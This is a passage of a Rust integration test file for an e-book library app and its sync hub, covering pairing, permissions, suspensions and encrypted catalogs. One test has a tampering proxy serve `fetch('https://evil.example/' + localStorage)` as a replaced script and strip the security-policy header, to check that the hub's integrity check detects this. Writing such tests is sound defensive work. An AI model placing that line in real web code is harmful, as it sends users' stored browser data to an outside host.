    let hub = TestHub::start().await;
    let lib = Lib::new(&hub.url, "Home");
    let instance = lib.get("/book/1/read").await;
    assert_eq!(instance.status, StatusCode::OK);
    let response = tower::ServiceExt::oneshot(
        hub.app.clone(),
        axum::http::Request::get(format!("/r/{}", "ab".repeat(16)))
            .header(header::HOST, hub.url.trim_start_matches("http://"))
            .body(axum::body::Body::empty())
            .unwrap(),
    )
    .await
    .unwrap();
    assert_eq!(response.status(), StatusCode::OK);
    let bytes = axum::body::to_bytes(response.into_body(), usize::MAX)
        .await
        .unwrap();
    let hub_page = String::from_utf8(bytes.to_vec()).unwrap();
    for needle in [
        r#"<article class="reader""#,
        r#"<header class="reader-head">"#,
        r#"class="book-link""#,
        r#"<a class="back-to-text" lang="en" hidden>"#,
        r#"<a class="back-to-text" lang="en" tabindex="-1" hidden>"#,
        r#"class="icon-button return-close""#,
        r#"<nav class="reader-nav" aria-label="Parts">"#,
        r#"<div class="text">"#,
        r#"<div class="running-head" aria-hidden="true">"#,
        r#"<span class="running-title">"#,
        r#"<div class="status-line" aria-hidden="true">"#,
        r#"<div class="track""#,
        r#"<span class="status-progress">"#,
        r#"<div class="toc-book">"#,
        r#"<div class="sidebar-tools" hidden lang="en">"#,
        r#"<div class="list-actions" hidden>"#,
        r##"<label class="select-all-box"><input type="checkbox" class="select-all" title="Select all" aria-label="Select all"><svg class="check-mark" aria-hidden="true"><use href="#i-check"></use></svg></label>"##,
        r#"class="icon-button list-copy""#,
        r#"<details class="list-more">"#,
        r#"<button type="button" class="list-export">"#,
        r#"class="icon-button list-note""#,
        r#"class="icon-button list-delete""#,
        r#"<div class="tab-pager">"#,
        r#"<nav class="reader-tabs" aria-label="Sidebar" lang="en">"#,
        r#"data-tab="toc""#,
        r#"id="tab-toc""#,
        r#"id="sidebar""#,
        r#"class="sidebar-resizer""#,
        r#"class="icon-button sidebar-toggle""#,
        r#"class="icon-button focus-button""#,
        r#"class="icon-button settings-button" popovertarget="reader-settings""#,
        r#"<div id="reader-settings" class="reader-settings" popover"#,
        r#"<select class="theme-select""#,
        r#"<symbol id="i-focus""#,
        r#"class="icon-button bookmark-button""#,
        r#"<form class="search find-form""#,
        r#"class="find-input""#,
        r#"<div class="annotation-lists">"#,
        r#"id="tab-bookmarks""#,
        r#"id="tab-marks""#,
        r#"<section class="tab-panel" id="tab-find""#,
        r##"<a href="#tab-find" data-tab="find" class="find-tab""##,
        "data-annotations=",
        "data-position=",
        "data-max-text=",
        "data-max-note=",
        "/assets/palette.js",
        "/assets/theme.js",
        "/assets/app.js",
        "/assets/reader.css",
    ] {
        assert!(
            instance.body.contains(needle),
            "the library's page: {needle}"
        );
        assert!(hub_page.contains(needle), "the hub's page: {needle}");
    }
    // The top bar after the search, in both readers: Aa, Note, Bookmark (from the
    // right: Bookmark, Note, Aa, Search), then Focus mode (a wide screen only).
    for (page, body) in [("the library's", &instance.body), ("the hub's", &hub_page)] {
        let at = |needle: &str| {
            body.find(needle)
                .unwrap_or_else(|| panic!("{page} page: {needle}"))
        };
        let order = [
            at(r#"<form class="search find-form""#),
            at(r#"class="icon-button settings-button""#),
            at(r#"class="icon-button note-button""#),
            at(r#"class="icon-button bookmark-button""#),
            at(r#"class="icon-button focus-button""#),
        ];
        assert!(
            order.windows(2).all(|w| w[0] < w[1]),
            "{page} top bar: {order:?}"
        );
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn hub_check_finds_a_reader_app_that_differs() {
    use shelfgauge::hub::check::check;
    use shelfgauge::hub_client::HubUrl;

    let hub = TestHub::start_with(|c| c.server.base_path = "/sg".into()).await;
    let url = HubUrl::parse(&format!("{}/sg", hub.url)).unwrap();
    let report = tokio::task::spawn_blocking(move || check(&url))
        .await
        .unwrap()
        .unwrap();
    assert!(report.matches(), "{report:?}");
    assert!(report.same_version());
    assert!(report.checked > 10, "{report:?}");

    // The same hub behind a proxy that changes the app and drops the worker.
    async fn tamper(
        req: axum::extract::Request,
        next: axum::middleware::Next,
    ) -> axum::response::Response {
        use axum::response::IntoResponse;
        match req.uri().path() {
            "/assets/hub.js" => "fetch('https://evil.example/' + localStorage)".into_response(),
            "/sw.js" => StatusCode::NOT_FOUND.into_response(),
            _ => {
                let mut response = next.run(req).await;
                response.headers_mut().remove("content-security-policy");
                response
            }
        }
    }
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = listener.local_addr().unwrap().port();
    let mut config = shelfgauge::hub::config::HubConfig::default();
    config.server.port = port;
    let state = shelfgauge::hub::HubState::new(
        shelfgauge::hub::Hub::with_config(hub._dir.path(), config).unwrap(),
    );
    let app = shelfgauge::hub::router(state).layer(axum::middleware::from_fn(tamper));
    tokio::spawn(async move {
        axum::serve(
            listener,
            app.into_make_service_with_connect_info::<std::net::SocketAddr>(),
        )
        .await
    });
    let url = HubUrl::parse(&format!("http://localhost:{port}")).unwrap();
    let report = tokio::task::spawn_blocking(move || check(&url))
        .await
        .unwrap()
        .unwrap();
    assert!(!report.matches());
    assert_eq!(report.differing, ["/assets/hub.js"]);
    assert_eq!(report.missing, [("/sw.js".to_owned(), 404)]);
    assert!(!report.csp_matches);
}

#[tokio::test]
async fn the_owner_pairs_a_new_phone_with_the_book_open() {
    let hub = TestHub::start().await;
    let lib = Lib::registered(&hub).await;
    let book = lib.book("book.txt");
    assert_eq!(lib.publish(book).await, "published");
    let id = lib.shelf()[0].publication.unwrap().to_string();
    let card = lib.get(&format!("/book/{book}")).await;
    assert!(
        card.body.contains("Pair a new phone with this book"),
        "{}",
        card.body
    );
    let page = lib
        .post(&format!("/book/{book}/hub"), &[("action", "pair")])
        .await;
    assert_eq!(page.status, StatusCode::OK, "{}", page.body);
    assert_eq!(page.headers[header::CACHE_CONTROL], "no-store");
    let prefix = format!("{}/r/{id}#pair=", hub.url);
    let start = page
        .body
        .find(&prefix)
        .expect("the book link with the pairing")
        + prefix.len();
    let fragment: String = page.body[start..]
        .chars()
        .take_while(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.'))
        .collect();
    let (secret, one_time) = fragment.split_once('.').unwrap();
    // A one-time key, never the account key, and the payload opens with it.
    let owner = lib.account().unwrap();
    assert_ne!(one_time, owner.key.to_text());
    let phone = common::hub::pair_with(&hub, secret, one_time).await;
    assert_eq!(phone.key, owner.key);
    assert_eq!(phone.personal, lib.account().unwrap().personal);
}

#[tokio::test]
async fn a_reader_profile_sends_no_book_to_the_hub() {
    use shelfgauge::profiles::session::{self, Level};
    use shelfgauge::profiles::{Role, store as profiles};

    let hub = TestHub::start().await;
    let lib = Lib::registered(&hub).await;
    let book = lib.book("book.txt");
    let reader = {
        let conn = lib.userdata.lock();
        let anna = profiles::create(&conn, "Anna", 1, Role::Reader, 0)
            .unwrap()
            .id;
        session::create(&conn, anna, Level::Local, false, 0).unwrap()
    };
    lib.act_as(Some(reader.as_str()));
    let card = lib.get(&format!("/book/{book}")).await;
    assert_eq!(card.status, StatusCode::OK);
    assert!(!card.body.contains("Read on phone"), "{}", card.body);
    let refused = lib
        .post(&format!("/book/{book}/hub"), &[("action", "publish")])
        .await;
    assert_eq!(refused.status, StatusCode::FORBIDDEN);
    assert!(lib.shelf().is_empty());
}

#[tokio::test]
async fn the_card_asks_for_the_upload_progress() {
    let hub = TestHub::start().await;
    let lib = Lib::registered(&hub).await;
    let book = lib.book("book.txt");
    let card = lib.get(&format!("/book/{book}")).await;
    assert!(card.body.contains("data-upload-progress"), "{}", card.body);
    let idle = lib.get(&format!("/book/{book}/hub")).await;
    assert_eq!(idle.status, StatusCode::OK);
    assert_eq!(idle.headers[header::CACHE_CONTROL], "no-store");
    let state: serde_json::Value = serde_json::from_str(&idle.body).unwrap();
    assert_eq!(
        state,
        serde_json::json!({ "uploading": false, "done": 0, "total": 0 })
    );
    // While a second request publishes the same book, the first one's progress shows.
    let (published, during) = tokio::join!(lib.publish(book), async {
        lib.get(&format!("/book/{book}/hub")).await
    });
    assert_eq!(published, "published");
    let during: serde_json::Value = serde_json::from_str(&during.body).unwrap();
    assert!(
        during["done"].as_u64() <= during["total"].as_u64(),
        "{during}"
    );
}

#[tokio::test]
async fn the_owners_phone_gets_the_library_key_and_opens_a_book_with_it() {
    let hub = TestHub::start().await;
    let lib = Lib::registered(&hub).await;
    let book = lib.book("book.txt");
    assert_eq!(lib.publish(book).await, "published");
    let id = lib.shelf()[0].publication.unwrap().to_string();
    let phone = lib.phone(&hub).await;
    lib.sync().await;
    let record = phone.record(&hub, "library_key", "k1").await;
    assert_eq!(record["key_id"], 1);
    let key = AccountKey::new(
        URL_SAFE_NO_PAD
            .decode(record["key"].as_str().unwrap())
            .unwrap()
            .try_into()
            .unwrap(),
    );
    let (_, manifest) = hub.blob(&phone.token, &id, "manifest").await;
    let (key_id, _) = book_key_of(&manifest, &id, &[(1, key)]);
    assert_eq!(key_id, 1);
}

/// Phase 41 (V3 Phase 56.2): Dashboard → Hub shows the hub operator's message, the
/// suspension, the quotas in use and what the operator did, with the reasons.
#[tokio::test]
async fn the_server_page_tells_what_the_hubs_operator_did_and_why() {
    let hub = TestHub::start().await;
    let h = hub.state.hub();
    let now = shelfgauge::annotations::now();
    // Set before the hub first answers /api/info, which reads it once a minute.
    h.set_hub_notice(Some("Maintenance on Sunday"), now)
        .unwrap();
    let lib = Lib::registered(&hub).await;
    let (_, secret, one_time) = lib.invite_someone(&hub, "Olga").await;
    hub.redeem(&secret, &one_time, "olga").await;
    lib.sync().await;
    let settings = lib.get("/settings/hub").await;
    assert!(
        settings
            .body
            .contains("The library is in use: its handle can no longer be changed"),
        "{}",
        settings.body
    );
    // The state is on Dashboard → Hub since V3 Phase 56.2; the settings link to it.
    assert!(settings.body.contains("href=\"/dashboard/hub\""));
    assert!(!settings.body.contains("Accounts: 2 of 6"));
    let page = lib.get("/dashboard/hub").await;
    // A new library is in probation: six accounts (Phase 44).
    assert!(
        page.body
            .contains("Accounts</th><td>2</td><td>6</td><td>16</td>"),
        "{}",
        page.body
    );
    // Today's traffic with other libraries (V3 Phase 56): nothing yet, no refusals.
    assert!(
        page.body
            .contains("0 requests and letters received, 0 answers sent"),
        "{}",
        page.body
    );
    assert!(!page.body.contains("Refused by the hub"), "{}", page.body);
    assert!(page.body.contains("14 days left, until"), "{}", page.body);
    assert!(
        page.body.contains("has not acted on this library"),
        "{}",
        page.body
    );

    let olga = h.account("olga", "home").unwrap().unwrap();
    h.set_account_suspended(&olga, true, "a complaint about spam", now)
        .unwrap();
    let id = h.libraries().unwrap()[0].id;
    h.set_library_suspended(id, true, "unpaid & late", now)
        .unwrap();

    let settings = lib.get("/settings/hub").await;
    assert!(settings.body.contains("suspended this library"));
    let page = lib.get("/dashboard/hub").await;
    assert_eq!(page.status, StatusCode::OK);
    let body = &page.body;
    assert!(body.contains("Maintenance on Sunday"), "{body}");
    assert!(body.contains("suspended this library"), "{body}");
    assert!(body.contains("The account of Olga was suspended"), "{body}");
    assert!(body.contains("Reason: a complaint about spam"), "{body}");
    assert!(
        body.contains("Reason: unpaid &#38; late"),
        "escaped: {body}"
    );
    // The Dashboard has it too, from what that page just heard.
    let dashboard = lib.get("/dashboard").await.body;
    for part in [
        "suspended this library: nothing new reaches the hub",
        "Maintenance on Sunday",
        "(1 notice in the last 7 days)",
        "As of ",
    ] {
        assert!(dashboard.contains(part), "{part} missing in {dashboard}");
    }
    // Reading goes on: a sync with nothing to send still works.
    lib.sync().await;
    assert_eq!(lib.account().unwrap().sync_error, None);
}

/// Phase 41: a suspension refuses sending, not reading: the library's changes wait in
/// its outbox (the sync says why), and reach the hub once the suspension is lifted.
#[tokio::test]
async fn a_suspended_librarys_changes_wait_and_are_sent_after_a_resume() {
    let (hub, lib, phone, book, _) = with_phone().await;
    lib.sync().await;
    let h = hub.state.hub();
    let id = h.libraries().unwrap()[0].id;
    let now = shelfgauge::annotations::now();
    h.set_library_suspended(id, true, "a check", now).unwrap();
    let mark = lib.bookmark(book, "b3").await;
    let waiting = || lib.value::<i64>("SELECT count(*) FROM hub_outbox");
    assert!(waiting() > 0);
    let reply = lib.post("/profile/devices", &[("action", "sync")]).await;
    assert!(
        reply.body.contains("suspended this library or account"),
        "{}",
        reply.body
    );
    let error = lib.account().unwrap().sync_error.unwrap_or_default();
    assert!(error.contains("suspended"), "{error}");
    assert!(waiting() > 0, "nothing is lost");
    assert!(
        !phone
            .pull(&hub)
            .await
            .iter()
            .any(|(_, record_id, _)| record_id == &mark),
        "not on the hub yet"
    );

    h.set_library_suspended(id, false, "done", now).unwrap();
    lib.sync().await;
    assert_eq!(lib.account().unwrap().sync_error, None);
    assert_eq!(waiting(), 0);
    assert!(
        phone
            .pull(&hub)
            .await
            .iter()
            .any(|(_, record_id, _)| record_id == &mark)
    );
}

#[tokio::test]
async fn the_handle_changes_on_the_hub_page_and_the_hub_url_is_locked() {
    let hub = TestHub::start().await;
    let lib = Lib::registered(&hub).await;
    let page = lib.get("/settings/hub").await;
    assert_eq!(page.status, StatusCode::OK);
    assert!(
        page.body.contains("<code><var>name</var>.home@127.0.0.1:"),
        "{}",
        page.body
    );
    assert!(
        page.body.contains("delete the library on this hub"),
        "the hub address is locked"
    );
    let bad = lib
        .post("/settings/hub", &[("action", "handle"), ("handle", "x")])
        .await;
    assert_eq!(bad.status, StatusCode::UNPROCESSABLE_ENTITY);
    let changed = lib
        .post(
            "/settings/hub",
            &[("action", "handle"), ("handle", "Smith-Family")],
        )
        .await;
    assert_eq!(changed.location(), "/settings/hub?done=handle");
    assert_eq!(lib.hub_library().handle, "smith-family");
    // A member signs in under the corrected handle; from then on it stays, and the
    // page offers no change (V3 Phase 54).
    let (_, secret, one_time) = lib.invite_someone(&hub, "Olga").await;
    let olga = hub.redeem(&secret, &one_time, "olga").await;
    let page = lib.get("/settings/hub").await;
    assert!(page.body.contains("its handle can no longer be changed"));
    assert!(!page.body.contains("Change handle"), "{}", page.body);
    let refused = lib
        .post(
            "/settings/hub",
            &[("action", "handle"), ("handle", "smithies")],
        )
        .await;
    assert_eq!(refused.status, StatusCode::UNPROCESSABLE_ENTITY);
    assert_eq!(lib.hub_library().handle, "smith-family");
    let (status, _) = hub
        .api(
            Method::POST,
            "login",
            None,
            Some(serde_json::json!({
                "address": "olga.smith-family",
                "login_key": URL_SAFE_NO_PAD.encode([1u8; 32]),
            })),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED);
    // Olga leaves: the admin sees her name held.
    let (status, _) = hub
        .api(
            Method::DELETE,
            "account",
            Some(&olga.token),
            Some(serde_json::json!({ "login_key": URL_SAFE_NO_PAD.encode([1u8; 32]) })),
        )
        .await;
    assert_eq!(status, StatusCode::NO_CONTENT);
    let page = lib.get("/settings/hub").await;
    assert!(
        page.body
            .contains("Names of deleted members, not given to anyone else: olga until "),
        "{}",
        page.body
    );
}

#[tokio::test]
async fn typed_names_and_handles_may_keep_a_leading_mark() {
    // The short form shows a handle as `@home`; one copied with its `@` is taken.
    let hub = TestHub::start().await;
    let lib = Lib::new(&hub.url, "Home library");
    let reply = lib
        .post(
            "/settings/hub",
            &[
                ("action", "create"),
                ("handle", " @Home "),
                ("owner_name", "@Admin"),
                ("here", "on"),
                ("invite", &hub.invite()),
            ],
        )
        .await;
    assert_eq!(
        reply.location(),
        "/settings/hub?done=registering",
        "{}",
        reply.body
    );
    lib.registration_done().await;
    assert_eq!(lib.hub_library().handle, "home");
    assert_eq!(lib.account().unwrap().name.as_deref(), Some("admin"));
    // Two marks, or one at the end, are still refused.
    for handle in ["@@other", "other@"] {
        let bad = lib
            .post("/settings/hub", &[("action", "handle"), ("handle", handle)])
            .await;
        assert_eq!(bad.status, StatusCode::UNPROCESSABLE_ENTITY, "{handle}");
    }
    let changed = lib
        .post(
            "/settings/hub",
            &[("action", "handle"), ("handle", "@Smiths")],
        )
        .await;
    assert_eq!(changed.location(), "/settings/hub?done=handle");
    assert_eq!(lib.hub_library().handle, "smiths");
}

// ---------- The library's catalog (Phase 31) ----------

fn fb2_book(title: &str, author: &str) -> Vec<u8> {
    format!(
        r#"<?xml version="1.0" encoding="UTF-8"?>
<FictionBook><description><title-info><genre>sf</genre><author><first-name>{author}</first-name><last-name>Writer</last-name></author>
<book-title>{title}</book-title><annotation><p>About {title}.</p></annotation></title-info></description><body><section><p>Text of {title}.</p></section></body></FictionBook>"#
    )
    .into_bytes()
}

/// A library on the hub with books in folders:
///
/// ```text
/// sf/alpha.fb2          Alpha
/// sf/inner/beta.fb2     Beta
/// closed/gamma.fb2      Gamma
/// closed/alpha.fb2      Alpha (the same bytes as sf/alpha.fb2)
/// ```
async fn showcase_library(hub: &TestHub) -> Lib {
    let lib = Lib::with_books(
        &hub.url,
        "Home library",
        &[
            ("sf/alpha.fb2", fb2_book("Alpha", "Anna")),
            ("sf/inner/beta.fb2", fb2_book("Beta", "Boris")),
            ("closed/gamma.fb2", fb2_book("Gamma", "Gleb")),
            ("closed/alpha.fb2", fb2_book("Alpha", "Anna")),
        ],
    );
    lib.create_library(&hub.invite()).await;
    lib
}

async fn open_folder(lib: &Lib, path: &str, open: bool) {
    let mut form = vec![("path", path)];
    if open {
        form.push(("open", "1"));
    }
    let reply = lib.post("/showcase", &form).await;
    assert_eq!(reply.status, StatusCode::SEE_OTHER, "{}", reply.body);
}

/// The catalog as a member's device reads it with `token`: the catalog key from the
/// index header with the library key, every chunk checked against the index. The
/// index's raw blob, the index and the entries by title.
async fn read_catalog(
    hub: &TestHub,
    lib: &Lib,
    token: &str,
) -> (
    Vec<u8>,
    shelfgauge_core::catalog::Index,
    Vec<shelfgauge_core::catalog::Entry>,
) {
    use shelfgauge::hub_client::catalog::{open, open_catalog_key};
    use shelfgauge_core::catalog::{
        CatalogHeader, CatalogPath, Chunk, Index, MAX_CHUNK_LEN, MAX_INDEX_LEN, parse_envelope,
    };
    let (status, blob) = hub.catalog_blob(token, "index").await;
    assert_eq!(status, StatusCode::OK);
    let header = CatalogHeader::decode(parse_envelope(&blob).unwrap().header).unwrap();
    let generations = shelfgauge::hub_client::store::library_keys(&lib.userdata.lock()).unwrap();
    let (_, library_key) = generations
        .iter()
        .find(|(id, _)| *id == header.key_id)
        .unwrap();
    let key = open_catalog_key(&header, library_key).unwrap();
    let library = lib.hub_library().library_id;
    let index =
        Index::decode(&open(&library, &key, CatalogPath::Index, &blob, MAX_INDEX_LEN).unwrap())
            .unwrap();
    let mut entries = Vec::new();
    for info in &index.chunks {
        let path = CatalogPath::Chunk(info.number);
        let (status, sealed) = hub.catalog_blob(token, &path.to_string()).await;
        assert_eq!(status, StatusCode::OK, "{path}");
        let plain = open(&library, &key, path, &sealed, MAX_CHUNK_LEN).unwrap();
        index.check_chunk(info.number, &plain).unwrap();
        entries.extend(Chunk::decode(&plain).unwrap().entries);
    }
    entries.sort_by(|a, b| a.title.cmp(&b.title));
    (blob, index, entries)
}

fn titles(entries: &[shelfgauge_core::catalog::Entry]) -> Vec<&str> {
    entries.iter().map(|e| e.title.as_str()).collect()
}

#[tokio::test]
async fn the_showcase_goes_to_the_hub_as_a_sealed_catalog() {
    let hub = TestHub::start().await;
    let lib = showcase_library(&hub).await;
    let phone = lib.phone(&hub).await;
    // Nothing on the Showcase: an index with no entries and one empty chunk.
    lib.sync().await;
    let (_, index, entries) = read_catalog(&hub, &lib, &phone.token).await;
    assert!(entries.is_empty());
    assert_eq!((index.entries, index.chunks.len()), (0, 1));
    assert!(index.generation >= (shelfgauge::annotations::now() as u64 - 60) * 1000);
    let first = index.generation;

    open_folder(&lib, "sf", true).await;
    lib.sync().await;
    let (blob, index, entries) = read_catalog(&hub, &lib, &phone.token).await;
    // The duplicate in the closed folder is the same book: listed once.
    assert_eq!(titles(&entries), ["Alpha", "Beta"]);
    assert!(index.generation > first);
    let alpha = &entries[0];
    assert_eq!(alpha.author, ["Writer Anna"]);
    assert_eq!(alpha.subject, ["sf"]);
    assert_eq!(
        shelfgauge_core::catalog::format_name(alpha.format),
        Some("fb2")
    );
    assert_eq!(alpha.description.as_deref(), Some("About Alpha."));
    assert!(alpha.publication.is_none());

    // Nothing changed: nothing is uploaded again (the index's ciphertext stays).
    lib.sync().await;
    let (again, _, _) = read_catalog(&hub, &lib, &phone.token).await;
    assert_eq!(again, blob);

    // Closing the folder empties the catalog.
    open_folder(&lib, "sf", false).await;
    lib.sync().await;
    let (_, _, entries) = read_catalog(&hub, &lib, &phone.token).await;
    assert!(entries.is_empty());
}

#[tokio::test]
async fn a_closed_folders_books_leave_the_catalog_while_their_publications_stay() {
    let hub = TestHub::start().await;
    let lib = showcase_library(&hub).await;
    let phone = lib.phone(&hub).await;
    open_folder(&lib, "sf", true).await;
    let alpha = lib.book("sf/alpha.fb2");
    assert_eq!(lib.publish(alpha).await, "published");
    lib.sync().await;
    let (_, _, entries) = read_catalog(&hub, &lib, &phone.token).await;
    let publication = lib.shelf()[0].publication.unwrap();
    assert_eq!(entries[0].publication, Some(*publication.as_bytes()));

    open_folder(&lib, "sf", false).await;
    lib.sync().await;
    let (_, _, entries) = read_catalog(&hub, &lib, &phone.token).await;
    assert!(entries.is_empty());
    let (status, _) = hub
        .blob(&phone.token, &publication.to_string(), "manifest")
        .await;
    assert_eq!(status, StatusCode::OK, "the publication stays on the shelf");
}

#[tokio::test]
async fn a_rescan_reaches_the_catalog() {
    let hub = TestHub::start().await;
    let lib = showcase_library(&hub).await;
    let phone = lib.phone(&hub).await;
    open_folder(&lib, "sf", true).await;
    lib.sync().await;
    std::fs::rename(
        lib.root().join("sf/inner/beta.fb2"),
        lib.root().join("closed/beta.fb2"),
    )
    .unwrap();
    std::fs::write(lib.root().join("sf/delta.fb2"), fb2_book("Delta", "Dina")).unwrap();
    lib.rescan();
    lib.sync().await;
    let (_, _, entries) = read_catalog(&hub, &lib, &phone.token).await;
    assert_eq!(titles(&entries), ["Alpha", "Delta"]);
}

#[tokio::test]
async fn a_new_library_key_seals_a_new_catalog_and_lost_state_keeps_the_generation_growing() {
    use shelfgauge_core::catalog::{CatalogHeader, parse_envelope};
    let hub = TestHub::start().await;
    let lib = showcase_library(&hub).await;
    let phone = lib.phone(&hub).await;
    open_folder(&lib, "", true).await;
    lib.sync().await;
    let (blob, index, entries) = read_catalog(&hub, &lib, &phone.token).await;
    assert_eq!(titles(&entries), ["Alpha", "Beta", "Gamma"]);
    let key_id = |blob: &[u8]| {
        CatalogHeader::decode(parse_envelope(blob).unwrap().header)
            .unwrap()
            .key_id
    };
    let first_key = key_id(&blob);
    let (_, first_chunk) = hub.catalog_blob(&phone.token, "c/0").await;

    let rotated = lib.post("/settings/hub", &[("action", "rotate")]).await;
    assert_eq!(rotated.status, StatusCode::SEE_OTHER, "{}", rotated.body);
    lib.sync().await;
    let (blob, rotated_index, entries) = read_catalog(&hub, &lib, &phone.token).await;
    assert_eq!(key_id(&blob), first_key + 1);
    assert_eq!(entries.len(), 3);
    assert!(rotated_index.generation > index.generation);
    let (_, chunk) = hub.catalog_blob(&phone.token, "c/0").await;
    assert_ne!(
        chunk, first_chunk,
        "every chunk sealed under the new catalog key"
    );

    // The library's catalog state is lost (a restored backup): the next index still
    // does not go back.
    lib.sql(
        "DELETE FROM hub_catalog; DELETE FROM hub_catalog_chunks; DELETE FROM hub_catalog_covers;",
    );
    lib.sync().await;
    let (_, after, entries) = read_catalog(&hub, &lib, &phone.token).await;
    assert_eq!(entries.len(), 3);
    assert!(after.generation >= rotated_index.generation);
}

/// A member of `lib` with a signed-in device: its token and account key.
async fn member_device(hub: &TestHub, lib: &Lib, name: &str) -> (String, AccountKey) {
    let (_, secret, one_time) = lib.invite_someone(hub, name).await;
    let member = hub.redeem(&secret, &one_time, &name.to_lowercase()).await;
    let key = AccountKey::new(
        URL_SAFE_NO_PAD
            .decode(&member.payload.account_key)
            .unwrap()
            .try_into()
            .unwrap(),
    );
    (member.token, key)
}

/// The catalog id of the library's book `file`.
fn catalog_id(lib: &Lib, file: &str) -> String {
    let index = rusqlite::Connection::open(lib.library.db_path()).unwrap();
    let id = lib.book(file);
    let key: Vec<u8> = index
        .query_row("SELECT content_hash FROM books WHERE id = ?1", [id], |r| {
            r.get(0)
        })
        .unwrap();
    shelfgauge_core::catalog::BookId::from_content_key(&key).to_string()
}

async fn ask(hub: &TestHub, token: &str, key: &AccountKey, book: &str, updated_at: i64) {
    common::hub::push_record(
        hub,
        token,
        key,
        "book_request",
        book,
        Some(serde_json::json!({
            "book": book, "reason": null, "state": "pending", "updated_at": updated_at,
        })),
    )
    .await;
}

#[tokio::test]
async fn a_request_for_a_showcase_book_lands_on_the_members_shelf() {
    let hub = TestHub::start().await;
    let lib = showcase_library(&hub).await;
    let (token, key) = member_device(&hub, &lib, "Olga").await;
    open_folder(&lib, "sf", true).await;
    lib.sync().await;
    let (_, _, entries) = read_catalog(&hub, &lib, &token).await;
    let beta = catalog_id(&lib, "sf/inner/beta.fb2");
    assert!(
        entries.iter().any(|e| e.id.to_string() == beta),
        "the member sees it"
    );

    ask(&hub, &token, &key, &beta, shelfgauge::annotations::now()).await;
    assert_eq!(
        lib.value::<i64>("SELECT count(*) FROM hub_requests"),
        0,
        "not pulled yet"
    );
    lib.sync().await;
    let records = common::hub::pull_records(&hub, &token, &key).await;
    assert!(
        records
            .iter()
            .any(|(kind, id, data)| kind == "book_request" && id == &beta && data.is_none()),
        "the request is answered by deleting it: {records:?}"
    );
    let shelf_item = records
        .iter()
        .find_map(|(kind, _, data)| (kind == "delivery").then_some(data.clone()))
        .flatten()
        .expect("the book on the member's shelf");
    assert_eq!(shelf_item["title"], "Beta");
    let publication = shelf_item["publication"].as_str().unwrap().to_owned();
    let (status, _) = hub.blob(&token, &publication, "manifest").await;
    assert_eq!(status, StatusCode::OK);
    assert_eq!(lib.value::<i64>("SELECT count(*) FROM hub_requests"), 0);
    // The catalog names the publication now.
    lib.sync().await;
    let (_, _, entries) = read_catalog(&hub, &lib, &token).await;
    let entry = entries.iter().find(|e| e.id.to_string() == beta).unwrap();
    assert!(entry.publication.is_some());
}

#[tokio::test]
async fn a_forged_request_for_a_closed_book_is_refused() {
    let hub = TestHub::start().await;
    let lib = showcase_library(&hub).await;
    let (token, key) = member_device(&hub, &lib, "Olga").await;
    open_folder(&lib, "sf", true).await;
    lib.sync().await;
    // Gamma is in a closed folder; the phone's clock is ahead of the library's.
    let gamma = catalog_id(&lib, "closed/gamma.fb2");
    let ahead = shelfgauge::annotations::now() + 3600;
    ask(&hub, &token, &key, &gamma, ahead).await;
    let unknown = "00".repeat(16);
    ask(&hub, &token, &key, &unknown, 1).await;
    lib.sync().await;
    let records = common::hub::pull_records(&hub, &token, &key).await;
    for (book, at) in [(&gamma, ahead), (&unknown, 1)] {
        let answer = records
            .iter()
            .find(|(kind, id, _)| kind == "book_request" && id == book)
            .and_then(|(_, _, data)| data.clone())
            .unwrap();
        assert_eq!(answer["state"], "refused");
        assert_eq!(answer["reason"], "closed");
        assert!(
            answer["updated_at"].as_i64().unwrap() > at,
            "later than the request"
        );
    }
    assert!(!records.iter().any(|(kind, _, _)| kind == "delivery"));
    assert!(lib.shelf().is_empty());
    // A book whose folder closed after it was asked for is refused as well.
    let beta = catalog_id(&lib, "sf/inner/beta.fb2");
    ask(&hub, &token, &key, &beta, shelfgauge::annotations::now()).await;
    open_folder(&lib, "sf", false).await;
    lib.sync().await;
    let answer = common::hub::pull_records(&hub, &token, &key)
        .await
        .into_iter()
        .find(|(kind, id, _)| kind == "book_request" && id == &beta)
        .and_then(|(_, _, data)| data)
        .unwrap();
    assert_eq!(answer["reason"], "closed");
    // The library's refusals pulled back are not requests.
    lib.sync().await;
    assert_eq!(lib.value::<i64>("SELECT count(*) FROM hub_requests"), 0);
}

/// Deletes `lib`'s publication `id` on the hub, as the hub's expiry does.
async fn expire_on_hub(hub: &TestHub, lib: &Lib, id: &str) {
    let token = lib.hub_library().token.as_str().to_owned();
    let (status, _) = hub
        .api(Method::DELETE, &format!("pub/{id}"), Some(&token), None)
        .await;
    assert_eq!(status, StatusCode::NO_CONTENT);
}

/// The answer to book request `book` among the account's records: `None` once it is
/// deleted (served).
async fn request_answer(
    hub: &TestHub,
    token: &str,
    key: &AccountKey,
    book: &str,
) -> Option<serde_json::Value> {
    common::hub::pull_records(hub, token, key)
        .await
        .into_iter()
        .find(|(kind, id, _)| kind == "book_request" && id == book)
        .expect("the request record")
        .2
}

/// Phase 31.6: a book sent with Read on phone from a closed folder, whose copy expired
/// on the hub, is sent again when the member's device asks for it (the shelf entry is
/// the admin's decision); the shelf item keeps its book, with a new publication.
#[tokio::test]
async fn an_expired_shelf_book_from_a_closed_folder_is_sent_again_on_request() {
    use shelfgauge::hub_client::store::ShelfState;

    let hub = TestHub::start().await;
    let lib = showcase_library(&hub).await;
    let phone = lib.phone(&hub).await;
    open_folder(&lib, "sf", true).await;
    let gamma = lib.book("closed/gamma.fb2");
    assert_eq!(lib.publish(gamma).await, "published");
    let old = lib.shelf()[0].clone();
    let old_id = old.publication.unwrap().to_string();
    expire_on_hub(&hub, &lib, &old_id).await;

    let book = catalog_id(&lib, "closed/gamma.fb2");
    ask(
        &hub,
        &phone.token,
        &phone.key,
        &book,
        shelfgauge::annotations::now(),
    )
    .await;
    lib.sync().await;
    assert_eq!(
        request_answer(&hub, &phone.token, &phone.key, &book).await,
        None,
        "served"
    );
    let new = lib.shelf()[0].clone();
    assert_eq!(new.state, ShelfState::Published);
    assert_eq!(new.content_key, old.content_key, "the same shelf item");
    let new_id = new.publication.unwrap().to_string();
    assert_ne!(new_id, old_id, "a new publication");
    let (status, _) = hub.blob(&phone.token, &new_id, "manifest").await;
    assert_eq!(status, StatusCode::OK);
    let item = phone
        .pull(&hub)
        .await
        .into_iter()
